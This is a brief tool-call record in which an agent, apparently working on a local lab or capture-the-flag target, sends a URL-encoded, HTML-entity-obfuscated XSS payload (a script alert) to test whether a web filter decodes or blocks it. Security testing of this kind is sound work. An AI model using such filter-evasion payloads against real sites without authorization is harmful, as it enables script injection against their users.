# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if HTML entities pass through the filter or get decoded-then-stripped","directly_call_identifier":"test_html_entity_encoded_value","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=%26%2360%3Bscript%26%2362%3Balert%28%27XSS%27%29%26%2360%3B%2Fscript%26%2362%3B","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/page"}}
```

